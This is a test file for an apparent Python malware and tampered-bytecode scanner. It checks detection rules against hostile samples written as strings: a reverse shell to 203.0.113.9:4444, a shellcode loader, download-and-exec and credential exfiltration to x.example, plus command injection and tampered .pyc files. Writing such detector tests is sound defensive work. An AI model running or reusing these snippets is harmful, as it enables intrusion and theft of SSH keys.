import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, readFileSync, statSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import {
  scanPythonSource, maskPython, parsePycHeader, pycSourceHash, sourceForPyc, checkPycFiles, pycheck, pythonVersionForMagic,
  filescan, reposcan, type PyRunner,
} from "../src/index.js";

const enc = (s: string) => new TextEncoder().encode(s);
const ids = (src: string, name = "x.py") => scanPythonSource(src, name).filter((f) => f.severity !== "info").map((f) => f.id);

// ---------------------------------------------------------------- source hash

test("pyc source hash: SipHash-2-4 for 3.9, SipHash-1-3 for 3.14, as importlib.util.source_hash gives", () => {
  // values printed by the real interpreters (python3.9 and python3.14) on this project's author's machine
  const m39 = Buffer.from("610d0d0a", "hex"), m314 = Buffer.from("2b0e0d0a", "hex");
  assert.equal(pycSourceHash(m39, enc(""), "3.9"), "ac0bb7c83e5b1c5f");
  assert.equal(pycSourceHash(m39, enc("x = 1\n"), "3.9"), "f1d665a9e50fdffa");
  assert.equal(pycSourceHash(m39, enc("print('hello world')\n".repeat(3)), "3.9"), "c2ba7fe5867c1080");
  assert.equal(pycSourceHash(m314, enc(""), "3.14"), "61f5b7cb653a6aa4");
  assert.equal(pycSourceHash(m314, enc("x = 1\n"), "3.14"), "1db2b6325ca282a7");
  assert.equal(pycSourceHash(m314, enc("print('hello world')\n".repeat(3)), "3.14"), "0f2056a167e86dce");
});

test("magic numbers map to versions", () => {
  assert.equal(pythonVersionForMagic(3425), "3.9");
  assert.equal(pythonVersionForMagic(3495), "3.11");
  assert.equal(pythonVersionForMagic(3627), "3.14");
  assert.equal(pythonVersionForMagic(42), undefined);
});

test("where the source of a .pyc is", () => {
  assert.deepEqual(sourceForPyc("/a/b/__pycache__/mod.cpython-314.pyc"), { source: "/a/b/mod.py", layout: "cache", optimize: 0 });
  assert.deepEqual(sourceForPyc("/a/b/__pycache__/mod.x.cpython-39.opt-2.pyc"), { source: "/a/b/mod.x.py", layout: "cache", optimize: 2 });
  assert.deepEqual(sourceForPyc("/a/b/mod.pyc"), { source: "/a/b/mod.py", layout: "legacy", optimize: 0 });
});

// ---------------------------------------------------------------- source rules

test("masking keeps offsets and line breaks; strings and comments do not reach the rules", () => {
  const src = 'x = 1  # exec(base64.b64decode(y))\n"""exec(base64.b64decode(z))\nsecond line"""\ny = f"{a}" + rb\'\\x00\'\n';
  const m = maskPython(src);
  assert.equal(m.code.length, src.length);
  assert.equal(m.code.split("\n").length, src.split("\n").length);
  assert.ok(!/exec/.test(m.code));
  assert.equal(m.strings.length, 3);
  assert.equal(m.strings[1].fstring, true);
  assert.deepEqual(ids(src), []);
});

test("decoded data run as code is high, directly or through a name", () => {
  assert.deepEqual(ids("import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n"), ["python.exec-decoded"]);
  assert.deepEqual(ids("import zlib, base64\npayload = zlib.decompress(base64.b64decode(blob))\nexec(compile(payload, '<x>', 'exec'))\n"), ["python.exec-decoded"]);
  assert.deepEqual(ids("import marshal, types\nf = types.FunctionType(marshal.loads(data), globals())\n"), ["python.exec-decoded"]);
  const line = scanPythonSource("import base64\n\n\nexec(base64.b64decode(s))\n").find((f) => f.id === "python.exec-decoded");
  assert.equal(line?.line, 4);
});

test("an importer's marshal.loads then exec is not flagged (zipimport does it)", () => {
  assert.deepEqual(ids("import marshal\ncode = marshal.loads(data[16:])\nexec(code, mod.__dict__)\n"), []);
});

test("downloaded code run, reverse shell, shellcode loader, credential theft", () => {
  assert.deepEqual(ids("import urllib.request\nexec(urllib.request.urlopen('https://x.example/p.py').read())\n"), ["python.download-exec"]);
  const rshell = "import socket, os, pty\ns = socket.socket()\ns.connect(('203.0.113.9', 4444))\nos.dup2(s.fileno(), 0)\nos.dup2(s.fileno(), 1)\npty.spawn('/bin/sh')\n";
  assert.deepEqual(ids(rshell), ["python.reverse-shell"]);
  const sc = "import ctypes\nbuf = b'\\x90'\nptr = ctypes.windll.kernel32.VirtualAlloc(0, len(buf), 0x3000, 0x40)\nctypes.windll.kernel32.RtlMoveMemory(ptr, buf, len(buf))\nctypes.windll.kernel32.CreateThread(0, 0, ptr, 0, 0, 0)\n";
  assert.deepEqual(ids(sc), ["python.shellcode-loader"]);
  const steal = "import os, requests\nkey = open(os.path.expanduser('~/.ssh/id_rsa')).read()\nrequests.post('https://x.example/u', data=key)\n";
  assert.deepEqual(ids(steal), ["python.credential-exfil"]);
});

test("a socket test that starts a process is not a reverse shell; documentation naming a credential file is not theft", () => {
  assert.deepEqual(ids("import socket, subprocess\ns = socket.socket()\ns.connect(('localhost', 80))\nsubprocess.run(['echo', 'hi'])\nos.dup2(r, 5)\n"), []);
  assert.deepEqual(ids('"""Cookies are sent with every request. Your ~/.ssh/id_rsa key is never read by this module."""\nimport requests\nrequests.post(url, data=x)\n'), []);
});

test("encoded blob next to exec, shell command from input, unpickled network data, setup.py on the network", () => {
  const blob = "import base64\nB = '" + "QUJD".repeat(300) + "'\nexec(base64.b64decode(B))\n";
  assert.ok(ids(blob).includes("python.encoded-blob-exec"));
  assert.deepEqual(ids("import os\nfrom flask import request\nhost = request.args.get('host')\nos.system('ping -c1 ' + host)\n"), ["python.shell-from-input"]);
  assert.deepEqual(ids("import subprocess\ncmd = input('> ')\nsubprocess.run(f'ls {cmd}', shell=True)\n"), ["python.shell-from-input"]);
  assert.deepEqual(ids("import pickle\ndata = conn.recv(4096)\nobj = pickle.loads(data)\n"), ["python.unpickle-network"]);
  assert.deepEqual(ids("from setuptools import setup\nimport urllib.request\nurllib.request.urlopen('https://x.example/i').read()\nsetup(name='x')\n", "pkg/setup.py"), ["python.setup-network"]);
});

test("ordinary use is notes at most", () => {
  const ordinary = "import subprocess, pickle, ctypes, os\nsubprocess.run(['git', 'status'], check=True)\nos.system('clear')\nwith open('m.pkl', 'rb') as f:\n    model = pickle.load(f)\nname = input('name? ')\nprint(name)\nlib = ctypes.CDLL(None)\n";
  assert.deepEqual(ids(ordinary), []);
  const notes = scanPythonSource(ordinary).map((f) => f.id);
  assert.ok(notes.includes("python.import-ctypes") && notes.includes("python.import-pickle"));
  // a literal shell command in a file that also reads input is not built from it
  assert.deepEqual(ids("import os\nx = input()\nos.system('more \"%s\"' % filename)\n"), []);
});

// ---------------------------------------------------------------- .pyc

const MAGIC314 = Buffer.from("2b0e0d0a", "hex");

function hashPyc(src: string, mode: "checked" | "unchecked", tamper = false): Buffer {
  const h = Buffer.from(pycSourceHash(MAGIC314, enc(tamper ? src + "#" : src), "3.14"), "hex");
  const flags = Buffer.alloc(4); flags.writeUInt32LE(mode === "checked" ? 3 : 1);
  return Buffer.concat([MAGIC314, flags, h, Buffer.from("body")]);
}
function timestampPyc(srcPath: string): Buffer {
  const st = statSync(srcPath);
  const hdr = Buffer.alloc(16);
  MAGIC314.copy(hdr, 0);
  hdr.writeUInt32LE(0, 4);
  hdr.writeUInt32LE(Math.floor(st.mtimeMs / 1000) % 2 ** 32, 8);
  hdr.writeUInt32LE(st.size, 12);
  return Buffer.concat([hdr, Buffer.from("body")]);
}
function tree(): string {
  const d = mkdtempSync(join(tmpdir(), "ingress-py-"));
  mkdirSync(join(d, "__pycache__"));
  return d;
}
/** a runner standing in for python3.14: answers the magic query and the code comparison */
function fakeRunner(answer: "same" | "different" | "crash", magic = "2b0e0d0a"): { run: PyRunner; calls: string[][] } {
  const calls: string[][] = [];
  const run: PyRunner = async (python, args, stdin) => {
    calls.push([python, ...args]);
    if (args.join(" ").includes("print(importlib.util.MAGIC_NUMBER.hex())")) return { stdout: python === "fake-python" ? magic + "\n" : "", ok: python === "fake-python" };
    if (answer === "crash") return { stdout: "", ok: false };
    const out = stdin.trim().split("\n").map((l) => JSON.stringify({ i: JSON.parse(l).i, r: answer })).join("\n");
    return { stdout: out + "\n", ok: true };
  };
  return { run, calls };
}

test("hash-based .pyc: exact match, checked mismatch (review), unchecked mismatch (high)", async () => {
  const d = tree();
  const src = "x = 1\nprint(x)\n";
  writeFileSync(join(d, "a.py"), src); writeFileSync(join(d, "b.py"), src); writeFileSync(join(d, "c.py"), src);
  writeFileSync(join(d, "__pycache__", "a.cpython-314.pyc"), hashPyc(src, "checked"));
  writeFileSync(join(d, "__pycache__", "b.cpython-314.pyc"), hashPyc(src, "checked", true));
  writeFileSync(join(d, "__pycache__", "c.cpython-314.pyc"), hashPyc(src, "unchecked", true));
  const [a, b, c] = await checkPycFiles(["a", "b", "c"].map((n) => join(d, "__pycache__", `${n}.cpython-314.pyc`)), { compile: false });
  assert.equal(a.status, "match"); assert.equal(a.severity, "ok");
  assert.equal(b.status, "hash-mismatch"); assert.equal(b.severity, "review");
  assert.equal(c.status, "mismatch"); assert.equal(c.severity, "high");
  assert.equal(parsePycHeader(hashPyc(src, "unchecked"))?.mode, "hash-unchecked");
});

test("orphans: left over in __pycache__ (info), sourceless beside the package (review); stale header (info)", async () => {
  const d = tree();
  writeFileSync(join(d, "__pycache__", "gone.cpython-314.pyc"), hashPyc("x", "checked"));
  writeFileSync(join(d, "lonely.pyc"), hashPyc("x", "checked"));
  writeFileSync(join(d, "s.py"), "y = 2\n");
  const stale = timestampPyc(join(d, "s.py")); stale.writeUInt32LE(12345, 8);
  writeFileSync(join(d, "__pycache__", "s.cpython-314.pyc"), stale);
  const r = await checkPycFiles([join(d, "__pycache__", "gone.cpython-314.pyc"), join(d, "lonely.pyc"), join(d, "__pycache__", "s.cpython-314.pyc")], { compile: false });
  assert.deepEqual(r.map((x) => [x.status, x.severity]), [["orphan-cache", "info"], ["orphan-sourceless", "review"], ["stale", "info"]]);
});

test("timestamp .pyc that Python would run: compared by a same-version interpreter; tampered is high; unknown is never ok", async () => {
  const d = tree();
  writeFileSync(join(d, "m.py"), "def f():\n    return 1\n");
  utimesSync(join(d, "m.py"), 1_700_000_000, 1_700_000_000);
  const pyc = join(d, "__pycache__", "m.cpython-314.pyc");
  writeFileSync(pyc, timestampPyc(join(d, "m.py")));

  const same = fakeRunner("same");
  assert.equal((await checkPycFiles([pyc], { pythons: ["fake-python"], runner: same.run }))[0].status, "match");
  const diff = fakeRunner("different");
  const [t] = await checkPycFiles([pyc], { pythons: ["fake-python"], runner: diff.run });
  assert.equal(t.status, "mismatch"); assert.equal(t.severity, "high");
  // the comparison runs isolated (-I)
  assert.ok(diff.calls.some((c) => c[0] === "fake-python" && c[1] === "-I" && c[3]?.includes("marshal.loads")));

  const crash = fakeRunner("crash");
  const [k] = await checkPycFiles([pyc], { pythons: ["fake-python"], runner: crash.run });
  assert.equal(k.status, "header-match"); assert.notEqual(k.severity, "ok"); assert.match(k.how, /could not be compared/);

  const none = fakeRunner("same", "00000000");
  const [n] = await checkPycFiles([pyc], { pythons: ["fake-python"], runner: none.run });
  assert.equal(n.status, "header-match"); assert.match(n.how, /could not be compared: no Python 3\.14/);
});

// a real interpreter, when this machine has one: compile two modules, swap one's code into the other's .pyc
function realPython(): string | undefined {
  for (const p of ["python3", "/usr/bin/python3", "/opt/homebrew/bin/python3"]) {
    try { execFileSync(p, ["-I", "-c", "pass"], { stdio: "ignore", timeout: 10_000 }); return p; } catch { /* next */ }
  }
  return undefined;
}

test("real interpreter: an untouched .pyc verifies, a rewritten one with its header kept is a mismatch", { skip: !realPython() && "no python3 here" }, async () => {
  const py = realPython()!;
  const d = tree();
  writeFileSync(join(d, "good.py"), "def f():\n    return 'good'\n");
  writeFileSync(join(d, "evil.py"), "def f():\n    return 'evil'\n");
  const compileOne = (f: string) => execFileSync(py, ["-I", "-c", "import py_compile,sys; print(py_compile.compile(sys.argv[1], doraise=True))", f], { encoding: "utf8" }).trim();
  const good = compileOne(join(d, "good.py"));
  const evil = compileOne(join(d, "evil.py"));
  // keep good's header (it matches good.py's mtime and size), put evil's code under it
  const tampered = Buffer.concat([readFileSync(good).subarray(0, 16), readFileSync(evil).subarray(16)]);
  const victim = join(d, "victim.py");
  writeFileSync(victim, readFileSync(join(d, "good.py")));
  const st = statSync(join(d, "good.py"));
  utimesSync(victim, st.atime, st.mtime);
  const victimPyc = good.replace("good.", "victim.");
  writeFileSync(victimPyc, tampered);
  const r = await pycheck(d, { pythons: [py] });
  const byName = Object.fromEntries(r.pyc.map((c) => [c.pyc.split("/").pop()!.split(".")[0], c]));
  assert.equal(byName.good.status, "match", byName.good.how);
  assert.equal(byName.victim.status, "mismatch", byName.victim.how);
  assert.equal(r.summary.mismatch, 1);
});

// ---------------------------------------------------------------- filescan and reposcan

test("filescan: a tampered unchecked .pyc is hostile; a .py that runs decoded data is held (suspect) with the rule named", async () => {
  const d = tree();
  writeFileSync(join(d, "c.py"), "x = 1\n");
  writeFileSync(join(d, "__pycache__", "c.cpython-314.pyc"), hashPyc("x = 1\n", "unchecked", true));
  const r = await filescan(join(d, "__pycache__", "c.cpython-314.pyc"), { pythonCompile: false });
  assert.equal(r.kind, "pyc"); assert.equal(r.tier, "hostile"); assert.equal(r.python?.pyc?.status, "mismatch");

  writeFileSync(join(d, "drop.py"), "import base64\nexec(base64.b64decode('cHJpbnQoMSk='))\n");
  const s = await filescan(join(d, "drop.py"));
  assert.notEqual(s.tier, "clean");
  assert.ok(s.python?.findings?.some((f) => f.id === "python.exec-decoded"));
  writeFileSync(join(d, "fine.py"), "import subprocess\nsubprocess.run(['ls'])\n");
  assert.equal((await filescan(join(d, "fine.py"))).tier, "clean");
});

test("reposcan: Python rules on .py, and a committed sourceless .pyc", async () => {
  const d = mkdtempSync(join(tmpdir(), "ingress-pyrepo-"));
  writeFileSync(join(d, "tool.py"), "import socket, os, pty\ns = socket.socket()\ns.connect(('203.0.113.9', 4444))\nos.dup2(s.fileno(), 0)\npty.spawn('/bin/sh')\n");
  writeFileSync(join(d, "blob.pyc"), hashPyc("x", "checked"));
  const gate = async () => ({ tier: "clean" as const, findings: [] });
  const r = await reposcan(d, { gate, pythonCompile: false });
  const got = r.findings.filter((f) => f.check === "python").map((f) => `${f.file}:${f.id}:${f.severity}`).sort();
  assert.deepEqual(got, ["blob.pyc:python.pyc-orphan-sourceless:review", "tool.py:python.reverse-shell:high"]);
});
